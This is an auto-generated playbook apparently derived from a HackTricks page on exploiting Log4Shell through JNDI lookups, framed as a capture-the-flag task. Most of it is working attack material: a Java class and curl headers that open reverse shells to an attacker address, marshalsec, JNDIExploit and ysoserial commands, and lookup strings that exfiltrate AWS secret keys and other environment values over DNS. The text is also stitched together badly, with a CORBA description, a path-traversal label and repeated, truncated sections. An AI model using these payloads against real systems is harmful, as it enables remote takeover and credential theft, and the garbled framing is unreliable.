# JNDI - Java Naming and Directory Interface & Log4Shell

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D701B256B734449C`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/deserialization/jndi-java-naming-and-directory-interface-and-log4shell.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/deserialization/jndi-java-naming-and-directory-interface-and-log4shell.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

CORBA (Common Object Request Broker Architecture) employs an Interoperable Object Reference (IOR) to uniquely identify remote objects. This reference includes essential information like: Type ID: Unique identifier for an interface. Codebase: URL for obtaining the stub class. Notably, CORBA isn't inherently vulnerable. Ensuring security typically involves: Installation of a Security Manager. Configuring the Security Manager to permit connections to potentially malicious codebases. This can be achieved through: Socket permission, e.g., permissions java.net.SocketPermission "*:1098-1099", "connect";. File read permissions, either universally (permission java.io.FilePermission ">", "read";) or for specific directories where malicious files might be placed. However, some vendor policies might be lenient and allow these connections by default.

## Concept

The vulnerability is introduced in Log4j because it supports a special syntax in the form ${prefix:name} where prefix is one of a number of different Lookups where name should be evaluated. For example, ${java:version} is the current running version of Java. LOG4J2-313 introduced a jndi Lookup feature. This feature enables the retrieval of variables through JNDI. Typically, the key is automatically prefixed with java:comp/env/. However, if the key itself includes a ":", this default prefix is not applied. With a : present in the key, as in ${jndi:ldap://example.com/a} there’s no prefix and the LDAP server is queried for the object. And these Lookups can be used in both the configuration of L

## Objective

Reproduce the documented solution for JNDI - Java Naming and Directory Interface & Log4Shell and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Local Discovery
- Verification
- RCE - Marshalsec with custom payload
- RCE - Marshalsec with custom payload (command 2)

## Tools

burpsuite, curl, wget, netcat, python, strings, file, docker

## Phases

### recon: **Local Discovery**

Search for local vulnerable versions of the library with:

```bash
find / -name "log4j-core*.jar" 2>/dev/null | grep -E "log4j\-core\-(1\.[^0]|2\.[0-9][^0-9]|2\.1[0-6])"
```

### analysis: **Verification**

Some of the platforms listed before will allow you to insert some variable data that will be logged when it’s requested.\ This can be very useful for 2 things: To verify the vulnerability To exfiltrate information abusing the vulnerability For example you could request something like:\ or like ${jndi:ldap://jv-${sys:java.version}-hn-${hostName}.ei4frk.dnslog.cn/a} and if a DNS request is received with the value of the env variable, you know the application is vulnerable. Other information you co

Documented artifact:
${env:AWS_ACCESS_KEY_ID}
${env:AWS_CONFIG_FILE}
${env:AWS_PROFILE}
${env:AWS_SECRET_ACCESS_KEY}
${env:AWS_SESSION_TOKEN}
${env:AWS_SHARED_CREDENTIALS_FILE}
${env:AWS_WEB_IDENTITY_TOKEN_FILE}
${env:HOSTNAME}
${env:JAVA_VERSION}
${env:PATH}
${env:USER}
${hostName}
${java.vendor}
${java:os}
${java:version}
${log4j:configParentLocation}
${sys:PROJECT_HOME}
${sys:file.separator}
${sys:java.class.path}
${sys:java.class.path}
${sys:java.class.version}
${sys:java.compiler}
${sys:java.ext.dirs}
${sys:java.home}
${sys:java.io.tmpdir}
${sys:java.library.path}
${sys:java.specification.name}
${sys:java.specification.vendor}
${sys:java.specification.version}
${sys:java.vendor.url}
${sys:java.vendor}
${sys:java.version}
${sys:java.vm.name}
${sys:java.vm.specification.name}
${sys:java.vm.specification.vendor}
${sys:java.vm.specification.version}
${sys:java.vm.vendor}
${sys:java.vm.version}
${sys:line.separator}
${sys:os.arch}
${sys:os.name}
${sys:os.version}
${sys:path.separator

### exploitation: RCE - Marshalsec with custom payload

You can test this in the THM box: https://tryhackme.com/room/solar Use the tool marshalsec (jar version available here). This approach establishes a LDAP referral server to redirect connections to a secondary HTTP server where the exploit will be hosted: To prompt the target to load a reverse shell code, craft a Java file named Exploit.java with the content below: Compile the Java file into a class file using: javac Exploit.java -source 8 -target 8. Next, initiate a HTTP server in the directory

```bash
java -cp marshalsec-0.0.3-SNAPSHOT-all.jar marshalsec.jndi.LDAPRefServer "http://:8000/#Exploit"
```

### exploitation: RCE - Marshalsec with custom payload (command 2)

You can test this in the THM box: https://tryhackme.com/room/solar Use the tool marshalsec (jar version available here). This approach establishes a LDAP referral server to redirect connections to a secondary HTTP server where the exploit will be hosted: To prompt the target to load a reverse shell code, craft a Java file named Exploit.java with the content below: Compile the Java file into a class file using: javac Exploit.java -source 8 -target 8. Next, initiate a HTTP server in the directory

```java
public class Exploit {
    static {
        try {
            java.lang.Runtime.getRuntime().exec("nc -e /bin/bash YOUR.ATTACKER.IP.ADDRESS 9999");
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}
```

### exploitation: RCE - Marshalsec with custom payload (command 3)

You can test this in the THM box: https://tryhackme.com/room/solar Use the tool marshalsec (jar version available here). This approach establishes a LDAP referral server to redirect connections to a secondary HTTP server where the exploit will be hosted: To prompt the target to load a reverse shell code, craft a Java file named Exploit.java with the content below: Compile the Java file into a class file using: javac Exploit.java -source 8 -target 8. Next, initiate a HTTP server in the directory

```bash
${jndi:ldap://:1389/Exploit}
```

### exploitation: RCE - **JNDIExploit**

{% hint style="info" %} Note that for some reason the author removed this project from github after the discovery of log4shell. You can find a cached version in https://web.archive.org/web/20211210224333/https://github.com/feihong-cs/JNDIExploit/releases/tag/v1.2 but if you want to respect the decision of the author use a different method to exploit this vuln. Moreover, you cannot find the source code in wayback machine, so either analyse the source code, or execute the jar knowing that you don'

```bash
wget https://web.archive.org/web/20211210224333/https://github.com/feihong-cs/JNDIExploit/releases/download/v1.2/JNDIExploit.v1.2.zip
unzip JNDIExploit.v1.2.zip
java -jar JNDIExploit-1.2-SNAPSHOT.jar -i {target_ip} -p 8888 # Use your private IP address and a port where the victim will be able to access
```

### exploitation: RCE - **JNDIExploit** (command 2)

{% hint style="info" %} Note that for some reason the author removed this project from github after the discovery of log4shell. You can find a cached version in https://web.archive.org/web/20211210224333/https://github.com/feihong-cs/JNDIExploit/releases/tag/v1.2 but if you want to respect the decision of the author use a different method to exploit this vuln. Moreover, you cannot find the source code in wayback machine, so either analyse the source code, or execute the jar knowing that you don'

```bash
ldap://null:1389/Basic/Dnslog/[domain]
ldap://null:1389/Basic/Command/Base64/[base64_encoded_cmd]
ldap://null:1389/Basic/ReverseShell/[ip]/[port]
# But there are a lot more
```

### exploitation: RCE - **JNDIExploit** (command 3)

{% hint style="info" %} Note that for some reason the author removed this project from github after the discovery of log4shell. You can find a cached version in https://web.archive.org/web/20211210224333/https://github.com/feihong-cs/JNDIExploit/releases/tag/v1.2 but if you want to respect the decision of the author use a different method to exploit this vuln. Moreover, you cannot find the source code in wayback machine, so either analyse the source code, or execute the jar knowing that you don'

```bash
# Create a file inside of th vulnerable host:
curl 127.0.0.1:8080 -H 'X-Api-Version: ${jndi:ldap://{target_ip}:1389/Basic/Command/Base64/dG91Y2ggL3RtcC9wd25lZAo=}'

# Get a reverse shell (only unix)
curl 127.0.0.1:8080 -H 'X-Api-Version: ${jndi:ldap://{target_ip}:1389/Basic/ReverseShell/{target_ip}/4444}'
curl 127.0.0.1:8080 -H 'X-Api-Version: ${jndi:ldap://{target_ip}:1389/Basic/Command/Base64/bmMgMTcyLjE3LjAuMSA0NDQ0IC1lIC9iaW4vc2gK}'
```

### exploitation: RCE - JNDI-Exploit-Kit

In a similar way to the previous exploit, you can try to use JNDI-Exploit-Kit to exploit this vulnerability.\ You can generate the URLs to send to the victim running: _This attack using a custom generated java object will work in labs like the THM solar room. However, this won’t generally work (as by default Java is not configured to load remote codebase using LDAP) I think because it’s not abusing a trusted class to execute arbitrary code._

```bash
# Get reverse shell in port 4444 (only unix)
java -jar JNDI-Injection-Exploit-1.0-SNAPSHOT-all.jar -L {target_ip}:1389 -J {target_ip}:8888 -S {target_ip}:4444

# Execute command
java -jar JNDI-Injection-Exploit-1.0-SNAPSHOT-all.jar -L {target_ip}:1389 -J {target_ip}:8888 -C "touch /tmp/log4shell"
```

### exploitation: RCE - ysoserial & JNDI-Exploit-Kit

This option is really useful to attack Java versions configured to only trust specified classes and not everyone. Therefore, ysoserial will be used to generate serializations of trusted classes that can be used as gadgets to execute arbitrary code (_the trusted class abused by ysoserial must be used by the victim java program in order for the exploit to work_). Using ysoserial or ysoserial-modified you can create the deserialization exploit that will be downloaded by JNDI: Use JNDI-Exploit-Kit t

```bash
# Rev shell via CommonsCollections5
java -jar ysoserial-modified.jar CommonsCollections5 bash 'bash -i >& /dev/tcp/{target_ip}/7878 0>&1' > /tmp/cc5.ser
```

### exploitation: RCE - ysoserial & JNDI-Exploit-Kit (command 2)

This option is really useful to attack Java versions configured to only trust specified classes and not everyone. Therefore, ysoserial will be used to generate serializations of trusted classes that can be used as gadgets to execute arbitrary code (_the trusted class abused by ysoserial must be used by the victim java program in order for the exploit to work_). Using ysoserial or ysoserial-modified you can create the deserialization exploit that will be downloaded by JNDI: Use JNDI-Exploit-Kit t

```bash
java -jar JNDI-Injection-Exploit-1.0-SNAPSHOT-all.jar -L {target_ip}:1389 -P /tmp/cc5.ser
```

### exploitation: Post-Log4Shell Exploitation

In this CTF writeup is well explained how it's potentially possible to abuse some features of Log4J. The security page of Log4j has some interesting sentences: From version 2.16.0 (for Java 8), the message lookups feature has been completely removed. Lookups in configuration still work. Furthermore, Log4j now disables access to JNDI by default. JNDI lookups in configuration now need to be enabled explicitly. From version 2.17.0, (and 2.12.3 and 2.3.1 for Java 7 and Java 6), only lookup strings i

Documented artifact:

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/deserialization/jndi-java-naming-and-directory-interface-and-log4shell.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/deserialization/jndi-java-naming-and-directory-interface-and-log4shell.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
